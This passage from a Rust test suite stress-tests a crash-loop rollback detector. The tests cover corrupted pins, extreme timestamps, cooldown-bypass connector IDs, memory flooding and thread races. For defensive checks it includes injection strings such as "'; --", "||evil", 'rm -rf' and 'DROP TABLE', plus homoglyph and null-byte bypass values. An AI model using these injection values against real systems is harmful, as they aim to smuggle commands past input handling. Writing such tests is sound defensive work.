                pin_hash: "legitimate_hash".to_string(),
                trusted: true,
            },
        ];

        for (pin_idx, corrupted_pin) in corrupted_pins.iter().enumerate() {
            println!(
                "Testing pin corruption attack {}: {}",
                pin_idx, corrupted_pin.version
            );

            // Attempt rollback evaluation with corrupted pin
            let corruption_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                eval_rollback_result(
                    &mut detector,
                    target_connector,
                    corrupted_pin,
                    2000 + pin_idx as u64,
                    &format!("pin_corruption_trace_{}", pin_idx),
                )
            }));

            match corruption_result {
                Ok(eval_result) => {
                    match eval_result {
                        Ok(decision) => {
                            // If corruption succeeds, verify security measures
                            if decision.triggered {
                                // Rollback triggered - verify pin validation
                                if let Some(ref target) = decision.rollback_target {
                                    // Verify target pin sanitization
                                    assert!(
                                        !target.version.contains('\0'),
                                        "Pin {}: Target version should not contain null bytes",
                                        pin_idx
                                    );
                                    assert!(
                                        !target.version.contains("rm -rf"),
                                        "Pin {}: Target version should not contain command injection",
                                        pin_idx
                                    );
                                    assert!(
                                        !target.version.contains("DROP TABLE"),
                                        "Pin {}: Target version should not contain SQL injection",
                                        pin_idx
                                    );

                                    assert!(
                                        !target.pin_hash.contains('\0'),
                                        "Pin {}: Target hash should not contain null bytes",
                                        pin_idx
                                    );
                                    assert!(
                                        !target.pin_hash.contains("';"),
                                        "Pin {}: Target hash should not contain SQL injection",
                                        pin_idx
                                    );

                                    assert!(
                                        !target.connector_id.contains('\0'),
                                        "Pin {}: Target connector ID should not contain null bytes",
                                        pin_idx
                                    );
                                    assert!(
                                        !target.connector_id.contains("\"injected\":"),
                                        "Pin {}: Target connector ID should not contain JSON injection",
                                        pin_idx
                                    );

                                    // Verify length limits
                                    assert!(
                                        target.version.len() <= 10000,
                                        "Pin {}: Target version should have reasonable length",
                                        pin_idx
                                    );
                                    assert!(
                                        target.pin_hash.len() <= 10000,
                                        "Pin {}: Target hash should have reasonable length",
                                        pin_idx
                                    );
                                }

                                // Verify rollback decision integrity
                                assert_eq!(
                                    decision.rollback_allowed, corrupted_pin.trusted,
                                    "Pin {}: Rollback allowed should match pin trust status",
                                    pin_idx
                                );

                                // Cross-connector validation
                                if corrupted_pin.connector_id != target_connector {
                                    assert!(
                                        !decision.triggered || !decision.rollback_allowed,
                                        "Pin {}: Cross-connector rollback should be rejected",
                                        pin_idx
                                    );
                                }
                            }

                            // Verify decision sanitization
                            assert!(
                                !decision.reason.contains('\0'),
                                "Pin {}: Decision reason should not contain null bytes",
                                pin_idx
                            );
                            assert!(
                                !decision.trace_id.contains('\0'),
                                "Pin {}: Decision trace ID should not contain null bytes",
                                pin_idx
                            );
                        }
                        Err(e) => {
                            // Expected behavior for many corruption attempts
                            match e {
                                CrashLoopError::PinUntrusted { .. } => {
                                    // Expected for untrusted pins
                                }
                                CrashLoopError::PinConnectorMismatch { .. } => {
                                    // Expected for wrong connector
                                }
                                _ => {
                                    // Other errors should be meaningful
                                    let error_msg = format!("{:?}", e);
                                    assert!(
                                        !error_msg.contains('\0'),
                                        "Pin {}: Error should not contain null bytes",
                                        pin_idx
                                    );
                                    assert!(
                                        !error_msg.contains("rm -rf"),
                                        "Pin {}: Error should not contain command injection",
                                        pin_idx
                                    );
                                }
                            }
                        }
                    }
                }
                Err(_) => {
                    // Panic during corruption handling - caught by catch_unwind
                    println!("Pin corruption {} caused panic (safely caught)", pin_idx);
                }
            }

            // Test incident recording with corrupted pins
            let incident_count_before = detector.incidents.len();

            // Incidents should be recorded safely regardless of pin corruption
            // (The incident was already recorded during evaluate_rollback)
            let incident_count_after = detector.incidents.len();
            assert!(
                incident_count_after >= incident_count_before,
                "Pin {}: Incidents should be recorded despite corruption",
                pin_idx
            );
        }

        // Test system integrity after corruption attacks. Any corrupted-pin
        // evaluation that triggered a rollback above cleared this connector's
        // crash window, and epoch 3000 is far outside the original window
        // anyway — rebuild a live crash window so the recovery evaluation
        // actually reaches the rollback path.
        for i in 0..10 {
            record_crash_traced(
                &mut detector,
                CrashEvent {
                    connector_id: target_connector.to_string(),
                    timestamp: format!("2024-01-01T13:{:02}:00Z", i),
                    reason: format!("recovery_crash_{}", i),
                },
                2990 + i,
            );
        }

        let clean_pin = KnownGoodPin {
            connector_id: target_connector.to_string(),
            version: "1.0.1".to_string(),
            pin_hash: "clean_hash".to_string(),
            trusted: true,
        };

        let recovery_result = eval_rollback_result(
            &mut detector,
            target_connector,
            &clean_pin,
            3000,
            "recovery_after_corruption",
        );

        assert!(
            recovery_result.is_ok(),
            "System should recover correctly after pin corruption attacks"
        );

        if let Ok(recovery_decision) = recovery_result {
            assert!(
                recovery_decision.triggered,
                "Clean pin should trigger rollback after sufficient crashes"
            );
            assert!(
                recovery_decision.rollback_allowed,
                "Clean pin should allow rollback"
            );
        }

        println!(
            "Pin corruption attack test completed: {} corrupted pins tested",
            corrupted_pins.len()
        );
    }

    #[test]
    fn test_extreme_adversarial_timestamp_manipulation_attack() {
        // Test timestamp manipulation attacks where attacker crafts malicious timestamps
        // to bypass sliding window detection, cause integer overflow, or manipulate timing

        let mut detector = CrashLoopDetector::new(CrashLoopConfig::default_config());
        let target_connector = "timestamp_victim";

        // Malicious timestamp manipulation patterns
        let malicious_timestamps = [
            // Extreme future timestamps
            u64::MAX,                // Maximum possible timestamp
            u64::MAX - 1,            // Near maximum
            18446744073709551615u64, // 2^64 - 1 explicitly
            9223372036854775807u64,  // i64::MAX (signed max)
            // Extreme past timestamps
            0,     // Unix epoch
            1,     // Minimal positive
            86400, // One day after epoch
            // Overflow attempt values
            18446744073709551000u64, // Near overflow boundary
            u64::MAX - 300,          // Just under max with window consideration
            u64::MAX / 2,            // Half of maximum range
            // Arithmetic edge cases
            300,           // Equal to typical window size
            299,           // Just under window
            301,           // Just over window
            600,           // Double window
            4294967295u64, // u32::MAX
            4294967296u64, // u32::MAX + 1
        ];

        for (ts_idx, malicious_timestamp) in malicious_timestamps.iter().enumerate() {
            println!(
                "Testing timestamp manipulation {}: timestamp {}",
                ts_idx, malicious_timestamp
            );

            // Create crash event with malicious timestamp
            let timestamp_attack_event = CrashEvent {
                connector_id: target_connector.to_string(),
                timestamp: format!("timestamp_{}", malicious_timestamp), // Non-standard format
                reason: format!("timestamp_manipulation_{}", ts_idx),
            };

            // Test crash recording with manipulated timestamp
            let record_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                record_crash_traced(
                    &mut detector,
                    timestamp_attack_event.clone(),
                    *malicious_timestamp,
                );
            }));

            match record_result {
                Ok(()) => {
                    // Test crash count with timestamp manipulation
                    let crash_count =
                        detector.crashes_in_window_for(target_connector, *malicious_timestamp);

                    // Verify crash counting handles extreme timestamps safely
                    assert!(
                        crash_count <= 100,
                        "Timestamp attack {}: Crash count should be bounded: {}",
                        ts_idx,
                        crash_count
                    );

                    // Test window calculation safety
                    let window_start = malicious_timestamp.saturating_sub(300); // Safe subtraction
                    let window = window_start..=*malicious_timestamp;
                    let crashes_alt = detector.crash_times_by_connector[target_connector]
                        .iter()
                        .filter(|timestamp| window.contains(*timestamp))
                        .count();

                    // Verify consistent counting
                    assert_eq!(
                        usize::try_from(crash_count).expect("bounded crash count"),
                        crashes_alt,
                        "Timestamp attack {}: Window calculation should be consistent",
                        ts_idx
                    );

                    // Test overflow in arithmetic operations
                    let future_timestamp = malicious_timestamp.saturating_add(1000);
                    let future_count =
                        detector.crashes_in_window_for(target_connector, future_timestamp);

                    // Moving `now` forward can legitimately REVEAL crashes
                    // this corpus recorded with future timestamps (the window
                    // is [now - w, now], and future-dated entries are hidden
                    // until now catches up) — so no monotonicity bound versus
                    // crash_count holds. The safety property is boundedness.
                    assert!(
                        future_count <= 100,
                        "Timestamp attack {}: Future count should be bounded: {}",
                        ts_idx,
                        future_count
                    );
                }
                Err(_) => {
                    println!("Timestamp attack {} caused panic (safely caught)", ts_idx);
                }
            }

            // Test cooldown calculations with extreme timestamps
            let cooldown_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                detector.in_cooldown_for(target_connector, *malicious_timestamp)
            }));

            match cooldown_result {
                Ok(in_cooldown) => {
                    // Cooldown calculation should complete without error
                    println!(
                        "Timestamp attack {}: cooldown status = {}",
                        ts_idx, in_cooldown
                    );
                }
                Err(_) => {
                    println!("Timestamp attack {} cooldown check caused panic", ts_idx);
                }
            }

            // Test evaluation with manipulated timestamps
            let pin = KnownGoodPin {
                connector_id: target_connector.to_string(),
                version: "1.0.0".to_string(),
                pin_hash: "timestamp_test_hash".to_string(),
                trusted: true,
            };

            let eval_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                eval_rollback_result(
                    &mut detector,
                    target_connector,
                    &pin,
                    *malicious_timestamp,
                    &format!("timestamp_eval_{}", ts_idx),
                )
            }));

            match eval_result {
                Ok(result) => {
                    match result {
                        Ok(decision) => {
                            // Verify decision timestamps are handled safely
                            assert!(
                                !decision.timestamp.is_empty(),
                                "Timestamp attack {}: Decision should have timestamp",
                                ts_idx
                            );
                            assert!(
                                decision.window_secs > 0,
                                "Timestamp attack {}: Window should be positive",
                                ts_idx
                            );

                            // Verify no overflow in crash count
                            assert!(
                                decision.crash_count <= 10000,
                                "Timestamp attack {}: Crash count should be reasonable",
                                ts_idx
                            );
                        }
                        Err(e) => {
                            // Error handling should be safe
                            let error_str = format!("{:?}", e);
                            assert!(
                                error_str.len() > 0,
                                "Timestamp attack {}: Error should be meaningful",
                                ts_idx
                            );
                        }
                    }
                }
                Err(_) => {
                    println!("Timestamp attack {} evaluation caused panic", ts_idx);
                }
            }
        }

        // Test timestamp ordering and consistency
        let ordered_timestamps = [1000u64, 2000, 3000, 4000, 5000];
        for (order_idx, &ts) in ordered_timestamps.iter().enumerate() {
            record_crash_traced(
                &mut detector,
                CrashEvent {
                    connector_id: "ordering_test".to_string(),
                    timestamp: format!("order_{}", order_idx),
                    reason: "ordering_crash".to_string(),
                },
                ts,
            );
        }

        // Verify ordered timestamps work correctly
        let ordered_count = detector.crashes_in_window_for("ordering_test", 5000);
        assert!(
            ordered_count > 0,
            "Ordered timestamps should register crashes"
        );
        assert!(
            ordered_count <= 5,
            "Ordered timestamps should not exceed actual crash count"
        );

        // Test concurrent timestamp attacks
        let concurrent_timestamps = [
            10000u64, 10000, 10000, 10000, 10000, // Same timestamp
            10001, 10001, 10002, 10002, 10003, // Close timestamps
        ];

        for (conc_idx, &ts) in concurrent_timestamps.iter().enumerate() {
            record_crash_traced(
                &mut detector,
                CrashEvent {
                    connector_id: "concurrent_test".to_string(),
                    timestamp: format!("concurrent_{}", conc_idx),
                    reason: "concurrent_crash".to_string(),
                },
                ts,
            );
        }

        let concurrent_count = detector.crashes_in_window_for("concurrent_test", 10010);
        assert!(
            concurrent_count > 0,
            "Concurrent timestamps should register"
        );
        assert!(
            concurrent_count <= 10,
            "Concurrent count should be reasonable"
        );

        println!(
            "Timestamp manipulation attack test completed: {} malicious timestamps + ordering + concurrency tested",
            malicious_timestamps.len()
        );
    }

    #[test]
    fn test_extreme_adversarial_cooldown_bypass_attack() {
        // Test cooldown bypass attacks where attacker attempts to circumvent
        // cooldown periods to trigger rapid rollbacks or bypass rate limiting

        let mut detector = CrashLoopDetector::new(CrashLoopConfig::default_config());
        let bypass_connector = "cooldown_bypass_target";

        // Create initial crash pattern to trigger rollback and cooldown
        for i in 0..6 {
            record_crash_traced(
                &mut detector,
                CrashEvent {
                    connector_id: bypass_connector.to_string(),
                    timestamp: format!("2024-01-01T12:{:02}:00Z", i),
                    reason: format!("initial_crash_{}", i),
                },
                1000 + i,
            );
        }

        // Trigger initial rollback to activate cooldown
        let pin = KnownGoodPin {
            connector_id: bypass_connector.to_string(),
            version: "1.0.0".to_string(),
            pin_hash: "initial_hash".to_string(),
            trusted: true,
        };

        let initial_rollback = eval_rollback_result(
            &mut detector,
            bypass_connector,
            &pin,
            1010,
            "initial_rollback_trace",
        );

        // Verify initial rollback succeeded and cooldown is active
        assert!(initial_rollback.is_ok());
        if let Ok(decision) = initial_rollback {
            if decision.triggered {
                assert!(detector.in_cooldown_for(bypass_connector, 1020));
            }
        }

        // Cooldown bypass attack vectors
        let bypass_attacks = [
            // Connector ID manipulation to bypass cooldown tracking
            ("cooldown_bypass_target ", "Trailing space bypass"),
            (" cooldown_bypass_target", "Leading space bypass"),
            ("cooldown_bypass_target\x00", "Null byte bypass"),
            ("cooldown_bypass_target\t", "Tab character bypass"),
            ("cooldown_bypass_target\n", "Newline bypass"),
            ("cooldown_bypass_target\r", "Carriage return bypass"),
            // Unicode variations
            ("cooldown_bypass_target\u{200B}", "Zero-width space bypass"),
            ("cooldown_bypass_target\u{FEFF}", "BOM bypass"),
            (
                "cooldown_bypass_target\u{034F}",
                "Combining character bypass",
            ),
            // Case variations
            ("Cooldown_Bypass_Target", "Case variation bypass"),
            ("COOLDOWN_BYPASS_TARGET", "Uppercase bypass"),
            ("cooldown_Bypass_Target", "Mixed case bypass"),
            // Character substitution
            ("cooldown_bypass_targe7", "Character substitution bypass"),
            ("cooldown_bypas5_target", "Middle character substitution"),
            ("c00ld0wn_bypass_target", "Multiple substitution bypass"),
            // Homograph attacks
            ("сooldown_bypass_target", "Cyrillic 'c' bypass"),
            ("cooldown_bуpass_target", "Cyrillic 'y' bypass"),
            ("cooldown_bypass_tаrget", "Cyrillic 'a' bypass"),
            // Injection attempts
            ("cooldown_bypass_target'; --", "SQL injection bypass"),
            ("cooldown_bypass_target||evil", "Command injection bypass"),
            ("cooldown_bypass_target\"injected", "Quote injection bypass"),
        ];

        let base_timestamp = 1100; // During cooldown period

        for (attack_idx, (bypass_connector_id, attack_description)) in
            bypass_attacks.iter().enumerate()
        {
            println!(
                "Testing cooldown bypass attack {}: {}",
                attack_idx, attack_description
            );

            // Attempt to record crashes with bypass connector ID
            for i in 0..6 {
                record_crash_traced(
                    &mut detector,
                    CrashEvent {
                        connector_id: bypass_connector_id.to_string(),
                        timestamp: format!("2024-01-01T13:{:02}:{:02}Z", attack_idx, i),
                        reason: format!("bypass_crash_{}_{}", attack_idx, i),
                    },
                    base_timestamp + (attack_idx * 100) as u64 + i,
                );
            }

            // Create pin for bypass connector
            let bypass_pin = KnownGoodPin {
                connector_id: bypass_connector_id.to_string(),
                version: format!("1.{}.0", attack_idx),
                pin_hash: format!("bypass_hash_{}", attack_idx),
                trusted: true,
            };

            // Attempt rollback evaluation during cooldown
            let bypass_timestamp = base_timestamp + (attack_idx * 100) as u64 + 10;
            let bypass_result = eval_rollback_result(
                &mut detector,
                bypass_connector_id,
                &bypass_pin,
                bypass_timestamp,
                &format!("bypass_eval_trace_{}", attack_idx),
            );

            // Analyze bypass attempt results
            match bypass_result {
                Ok(decision) => {
                    if decision.triggered && decision.rollback_allowed {
                        // Check if this is a legitimate bypass due to different connector
                        if bypass_connector_id != &bypass_connector {
                            // A different connector is legitimately allowed to
                            // roll back (the Ok itself proves the original
                            // connector's cooldown did not leak onto it), and
                            // that successful rollback starts the bypass
                            // connector's OWN cooldown.
                            assert!(
                                detector.in_cooldown_for(bypass_connector_id, bypass_timestamp),
                                "Attack {}: Bypass connector should now be in its own cooldown",
                                attack_idx
                            );
                        } else {
                            // Same connector during cooldown should be blocked
                            if detector.in_cooldown_for(bypass_connector, bypass_timestamp) {
                                panic!(
                                    "SECURITY VIOLATION: Cooldown bypass succeeded for attack {}: {}",
                                    attack_idx, attack_description
                                );
                            }
                        }
                    }

                    // Verify decision integrity
                    assert!(
                        !decision.connector_id.is_empty(),
                        "Attack {}: Decision should have valid connector ID",
                        attack_idx
                    );
                    assert!(
                        !decision.trace_id.is_empty(),
                        "Attack {}: Decision should have valid trace ID",
                        attack_idx
                    );
                }
                Err(e) => {
                    // Expected behavior during cooldown
                    match e {
                        CrashLoopError::CooldownActive { .. } => {
                            // Verify cooldown error is for correct connector
                            if let CrashLoopError::CooldownActive { connector_id, .. } = e {
                                // Should reference the actual connector being tested
                                assert!(
                                    !connector_id.is_empty(),
                                    "Attack {}: Cooldown error should have valid connector ID",
                                    attack_idx
                                );
                            }
                        }
                        _ => {
                            // Other errors may be valid depending on bypass type
                            let error_msg = format!("{:?}", e);
                            assert!(
                                !error_msg.is_empty(),
                                "Attack {}: Error should be meaningful",
                                attack_idx
                            );
                        }
                    }
                }
            }

            // The original connector's 60s cooldown (rollback at t=1010)
            // expired long before these attacks run (t >= 1110); the
            // isolation property is that a DIFFERENT connector's bypass
            // activity never re-arms it.
            assert!(
                !detector.in_cooldown_for(bypass_connector, bypass_timestamp),
                "Attack {}: bypass activity must not re-arm the original connector's expired cooldown",
                attack_idx
            );

            // Test incident logging for bypass attempts
            let incident_count = detector.incidents.len();
            assert!(
                incident_count > attack_idx,
                "Attack {}: Bypass attempts should generate incident logs",
                attack_idx
            );
        }

        // Test temporal cooldown bypass (waiting for cooldown to expire)
        let post_cooldown_timestamp = base_timestamp + 3700; // After default 60s cooldown + margin

        // Verify cooldown has expired
        assert!(
            !detector.in_cooldown_for(bypass_connector, post_cooldown_timestamp),
            "Cooldown should expire after sufficient time"
        );

        // Test legitimate rollback after cooldown expiration
        let post_cooldown_result = eval_rollback_result(
            &mut detector,
            bypass_connector,
            &pin,
            post_cooldown_timestamp,
            "post_cooldown_legitimate",
        );

        match post_cooldown_result {
            Ok(decision) => {
                // Should be allowed after cooldown expires
                if decision.crash_count >= 5 {
                    assert!(
                        decision.triggered,
                        "Rollback should be triggered after cooldown expires with sufficient crashes"
                    );
                    assert!(
                        decision.rollback_allowed,
                        "Rollback should be allowed after cooldown expires"
                    );
                }
            }
            Err(e) => {
                // May fail due to insufficient crashes in current window
                match e {
                    CrashLoopError::CooldownActive { .. } => {
                        panic!(
                            "Cooldown should have expired by timestamp {}",
                            post_cooldown_timestamp
                        );
                    }
                    _ => {
                        // Other errors acceptable
                    }
                }
            }
        }

        // Test rapid succession attacks after cooldown
        for rapid_idx in 0..5 {
            let rapid_result = eval_rollback_result(
                &mut detector,
                bypass_connector,
                &pin,
                post_cooldown_timestamp + rapid_idx,
                &format!("rapid_succession_{}", rapid_idx),
            );

            // Rapid evaluations should be handled safely
            assert!(
                rapid_result.is_ok() || rapid_result.is_err(),
                "Rapid succession evaluation {} should complete",
                rapid_idx
            );
        }

        println!(
            "Cooldown bypass attack test completed: {} bypass vectors + temporal bypass + rapid succession tested",
            bypass_attacks.len()
        );
    }

    #[test]
    fn test_extreme_adversarial_memory_exhaustion_via_incident_flooding() {
        // Test memory exhaustion attacks via incident flooding where attacker
        // attempts to consume excessive memory through crash event accumulation

        let mut detector = CrashLoopDetector::new(CrashLoopConfig::default_config());

        // Memory exhaustion attack patterns
        let memory_attack_scenarios = [
            // High-frequency crash flooding
            ("frequency_flood", 1000, "High frequency crash flooding"),
            // Large payload crashes
            ("large_payload", 100, "Large crash event payload"),
            // Many unique connectors
            ("unique_connectors", 500, "Many unique connector flooding"),
            // Mixed pattern flooding
            ("mixed_pattern", 300, "Mixed pattern memory pressure"),
        ];

        for (scenario_name, event_count, description) in memory_attack_scenarios.iter() {
            println!("Testing memory attack: {} - {}", scenario_name, description);

            use std::time::{Duration, Instant};
            let start_time = Instant::now();

            // Generate memory pressure events
            for event_idx in 0..*event_count {
                let crash_event = match *scenario_name {
                    "frequency_flood" => {
                        // High frequency with normal payloads
                        CrashEvent {
                            connector_id: "frequency_victim".to_string(),
                            timestamp: format!(
                                "2024-01-01T14:{:02}:{:02}Z",
                                (event_idx / 60) % 60,
                                event_idx % 60
                            ),
                            reason: format!("frequency_crash_{}", event_idx),
                        }
                    }
                    "large_payload" => {
                        // Large crash event payloads
                        CrashEvent {
                            connector_id: format!("large_connector_{}", event_idx % 10),
                            timestamp: format!("2024-01-01T15:00:{:02}Z", event_idx % 60),
                            reason: format!(
                                "large_crash_{}_{}_{}",
                                event_idx,
                                "A".repeat(1000), // Large reason field
                                "B".repeat(500)   // Additional payload
                            ),
                        }
                    }
                    "unique_connectors" => {
                        // Many unique connectors
                        CrashEvent {
                            connector_id: format!(
                                "unique_connector_{}_{}_{}",
                                event_idx,
                                "connector".repeat(10),
                                event_idx * 17 % 1000
                            ),
                            timestamp: format!("2024-01-01T16:00:{:02}Z", event_idx % 60),
                            reason: format!("unique_crash_{}", event_idx),
                        }
                    }
                    "mixed_pattern" => {
                        // Mixed patterns for complex memory pressure
                        CrashEvent {
                            connector_id: format!(
                                "mixed_{}_{}",
                                event_idx % 3,
                                if event_idx % 2 == 0 { "even" } else { "odd" }
                            ),
                            timestamp: format!(
                                "2024-01-01T17:{:02}:{:02}Z",
                                (event_idx / 60) % 60,
                                event_idx % 60
                            ),
                            reason: format!(
                                "mixed_crash_{}_{}_{}",
                                event_idx,
                                "pattern".repeat(event_idx % 5 + 1),
                                "X".repeat(event_idx % 100)
                            ),
                        }
                    }
                    _ => unreachable!(),
                };

                // Record crash event (potential memory exhaustion point)
                let record_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                    record_crash_traced(&mut detector, crash_event, 10000 + event_idx as u64);
                }));

                match record_result {
                    Ok(()) => {
                        // Successful recording
                    }
                    Err(_) => {
                        println!(
                            "Memory attack {} event {} caused panic (caught)",
                            scenario_name, event_idx
                        );
                        break; // Stop flooding on panic
                    }
                }

                // Periodically check memory pressure indicators
                if event_idx % 100 == 0 {
                    let elapsed = start_time.elapsed();

                    // Should not take excessive time per batch
                    assert!(
                        elapsed < Duration::from_secs(10),
                        "Memory attack {}: Recording should not take excessive time: {:?}",
                        scenario_name,
                        elapsed
                    );

                    // Check incident count growth
                    let incident_count = detector.incidents.len();
                    assert!(
                        incident_count <= event_idx + 100,
                        "Memory attack {}: Incident count should be bounded: {}",
                        scenario_name,
                        incident_count
                    );

                    // Sample crash count queries (should remain performant)
                    let sample_count = detector.crashes_in_window_for(
                        &format!("sample_connector_{}", event_idx % 10),
                        10000 + event_idx as u64,
                    );

                    // Crash count queries should complete quickly
                    assert!(
                        sample_count <= 1000,
                        "Memory attack {}: Crash count should be reasonable: {}",
                        scenario_name,
                        sample_count
                    );
                }
            }

            let total_duration = start_time.elapsed();
            println!(
                "Memory attack {} completed: {} events in {:?}",
                scenario_name, event_count, total_duration
            );

            // Verify system remains responsive after flooding
            assert!(
                total_duration < Duration::from_secs(30),
                "Memory attack {}: Total processing should complete in reasonable time",
                scenario_name
            );

            // Test system functionality after memory pressure
            let test_event = CrashEvent {
                connector_id: format!("post_flood_test_{}", scenario_name),
                timestamp: "2024-01-01T18:00:00Z".to_string(),
                reason: "post_flood_test_crash".to_string(),
            };

            let _post_flood_result = record_crash_traced(&mut detector, test_event, 20000);

            // Should remain functional after memory attack
            // (just verify it doesn't panic)

            let post_flood_count = detector
                .crashes_in_window_for(&format!("post_flood_test_{}", scenario_name), 20000);
            assert_eq!(
                post_flood_count, 1,
                "Memory attack {}: System should remain functional after flooding",
                scenario_name
            );
        }

        // Test memory pressure via incident accumulation
        let incident_count_before = detector.incidents.len();

        // Create many incidents through rollback attempts
        for incident_idx in 0..100 {
            let pin = KnownGoodPin {
                connector_id: format!("incident_connector_{}", incident_idx),
                version: "1.0.0".to_string(),
                pin_hash: format!("incident_hash_{}", incident_idx),
                trusted: true,
            };

            // This creates an incident regardless of outcome
            let _ = eval_rollback_result(
                &mut detector,
                &format!("incident_connector_{}", incident_idx),
                &pin,
                30000 + incident_idx as u64,
                &format!("incident_flood_{}", incident_idx),
            );
        }

        let incident_count_after = detector.incidents.len();
        let incidents_added = incident_count_after - incident_count_before;

        assert!(
            incidents_added > 0,
            "Incident flooding should create incidents"
        );
        assert!(
            incidents_added <= 100,
            "Incident count should be reasonable"
        );

        // Verify detector remains functional after incident flooding
        let final_test_event = CrashEvent {
            connector_id: "final_memory_test".to_string(),
            timestamp: "2024-01-01T19:00:00Z".to_string(),
            reason: "final_memory_test_crash".to_string(),
        };

        record_crash_traced(&mut detector, final_test_event, 40000);

        let final_count = detector.crashes_in_window_for("final_memory_test", 40000);
        assert_eq!(
            final_count, 1,
            "Detector should remain fully functional after all memory attacks"
        );

        println!(
            "Memory exhaustion attack test completed: {} scenarios + incident flooding tested",
            memory_attack_scenarios.len()
        );
    }

    #[test]
    fn test_extreme_adversarial_concurrent_rollback_race_exploitation() {
        // Test concurrent rollback race exploitation where multiple threads attempt
        // to exploit race conditions in rollback evaluation and cooldown management

        use std::sync::{Arc, Mutex};
        use std::thread;

        let detector = Arc::new(Mutex::new(CrashLoopDetector::new(
            CrashLoopConfig::default_config(),
        )));
        let race_connector = "concurrent_race_target";

        // Setup initial crash state for race conditions
        {
            let mut det =
                crate::lock_utils::try_lock(detector.as_ref(), "crash loop race setup detector")
                    .expect("crash loop race setup detector mutex should not be poisoned");
            for i in 0..8 {
                record_crash_traced(
                    &mut *det,
                    CrashEvent {
                        connector_id: race_connector.to_string(),
                        timestamp: format!("2024-01-01T20:{:02}:00Z", i),
                        reason: format!("race_setup_crash_{}", i),
                    },
                    50000 + i,
                );
            }
        }

        // Shared state for race condition analysis
        let race_results = Arc::new(Mutex::new(Vec::new()));

        // Concurrent race attack patterns
        let race_scenarios = [
            // Simultaneous rollback evaluation race
            (
                "simultaneous_rollback",
                20,
                "Simultaneous rollback evaluation",
            ),
            // Cooldown bypass race
            ("cooldown_race", 15, "Cooldown state race condition"),
            // Incident recording race
            ("incident_race", 25, "Incident recording race condition"),
            // Mixed operation race
            ("mixed_ops_race", 30, "Mixed operations race condition"),
        ];

        for (race_name, thread_count, description) in race_scenarios.iter() {
            println!("Testing race condition: {} - {}", race_name, description);

            let mut handles = vec![];

            // Launch concurrent attack threads
            for thread_id in 0..*thread_count {
                let detector_clone = Arc::clone(&detector);
                let results_clone = Arc::clone(&race_results);
                let race_name_clone = race_name.to_string();

                let handle = thread::spawn(move || {
                    let mut thread_results = Vec::new();

                    match race_name_clone.as_str() {
                        "simultaneous_rollback" => {
                            // Multiple threads attempt simultaneous rollback
                            for attempt in 0..10 {
                                let pin = KnownGoodPin {
                                    connector_id: race_connector.to_string(),
                                    version: format!(
                                        "race_{}_{}_{}",
                                        race_name_clone, thread_id, attempt
                                    ),
                                    pin_hash: format!("race_hash_{}_{}", thread_id, attempt),
                                    trusted: true,
                                };

                                let rollback_result = {
                                    match detector_clone.lock() {
                                        Ok(mut det) => eval_rollback_result(
                                            &mut *det,
                                            race_connector,
                                            &pin,
                                            60000 + (thread_id * 100) as u64 + attempt,
                                            &format!(
                                                "race_rollback_{}_{}_{}",
                                                race_name_clone, thread_id, attempt
                                            ),
                                        ),
                                        Err(_) => {
                                            thread_results.push((
                                                thread_id,
                                                attempt,
                                                "lock_poison".to_string(),
                                                false,
                                            ));
                                            continue;
                                        }
                                    }
                                };

                                // All setup crashes predate these requests by over 300 seconds.
                                if let Ok(decision) = &rollback_result {
                                    assert!(!decision.triggered);
                                    assert_eq!(decision.crash_count, 0);
                                }

                                thread_results.push((
                                    thread_id,
                                    attempt,
                                    "rollback".to_string(),
                                    rollback_result.is_ok(),
                                ));

                                // Brief yield to encourage race conditions
                                thread::yield_now();
                            }
                        }
                        "cooldown_race" => {
                            // Race condition in cooldown checking/setting
                            for attempt in 0..15 {
                                let cooldown_check = {
                                    match detector_clone.lock() {
                                        Ok(det) => {
                                            det.in_cooldown_for(race_connector, 61000 + attempt)
                                        }
                                        Err(_) => {
                                            thread_results.push((
                                                thread_id,
                                                attempt,
                                                "cooldown_lock_poison".to_string(),
                                                false,
                                            ));
                                            continue;
                                        }
                                    }
                                };

                                thread_results.push((
                                    thread_id,
                                    attempt,
                                    "cooldown_check".to_string(),
                                    cooldown_check,
                                ));

                                // Attempt rapid rollback evaluation during cooldown checks
                                let pin = KnownGoodPin {
                                    connector_id: race_connector.to_string(),
                                    version: "cooldown_race".to_string(),
                                    pin_hash: format!("cooldown_hash_{}", thread_id),
                                    trusted: true,
                                };

                                let eval_during_check = {
                                    match detector_clone.lock() {
                                        Ok(mut det) => eval_rollback_result(
                                            &mut *det,
                                            race_connector,
                                            &pin,
                                            61000 + attempt,
                                            &format!(
                                                "cooldown_race_{}_{}_{}",
                                                race_name_clone, thread_id, attempt
                                            ),
                                        ),
                                        Err(_) => {
                                            thread_results.push((
                                                thread_id,
                                                attempt,
                                                "eval_lock_poison".to_string(),
                                                false,
                                            ));
                                            continue;
                                        }
                                    }
                                };

                                let eval_success = eval_during_check.is_ok();
                                thread_results.push((
                                    thread_id,
                                    attempt,
                                    "eval_during_cooldown".to_string(),
                                    eval_success,
                                ));

                                thread::yield_now();
                            }
                        }
                        "incident_race" => {
                            // Race condition in incident recording
                            for attempt in 0..20 {
                                // Simultaneous crash recording and evaluation
                                let crash_event = CrashEvent {
                                    connector_id: race_connector.to_string(),
                                    timestamp: format!("race_{}_{}", thread_id, attempt),
                                    reason: format!("race_crash_{}_{}", thread_id, attempt),
                                };

                                let record_result = {
                                    match detector_clone.lock() {
                                        Ok(mut det) => {
                                            record_crash_traced(
                                                &mut *det,
                                                crash_event,
                                                62000 + (thread_id * 100) as u64 + attempt,
                                            );
                                            true
                                        }
                                        Err(_) => false,
                                    }
                                };

                                thread_results.push((
                                    thread_id,
                                    attempt,
                                    "crash_record".to_string(),
                                    record_result,
                                ));

                                // Immediate evaluation after recording
                                let pin = KnownGoodPin {
                                    connector_id: race_connector.to_string(),
                                    version: "incident_race".to_string(),
                                    pin_hash: format!("incident_hash_{}", thread_id),
                                    trusted: true,
                                };

                                let immediate_eval = {
                                    match detector_clone.lock() {
                                        Ok(mut det) => eval_rollback_result(
                                            &mut *det,
                                            race_connector,
                                            &pin,
                                            62000 + (thread_id * 100) as u64 + attempt + 1,
                                            &format!(
                                                "incident_eval_{}_{}_{}",
                                                race_name_clone, thread_id, attempt
                                            ),
                                        )
                                        .is_ok(),
                                        Err(_) => false,
                                    }
                                };

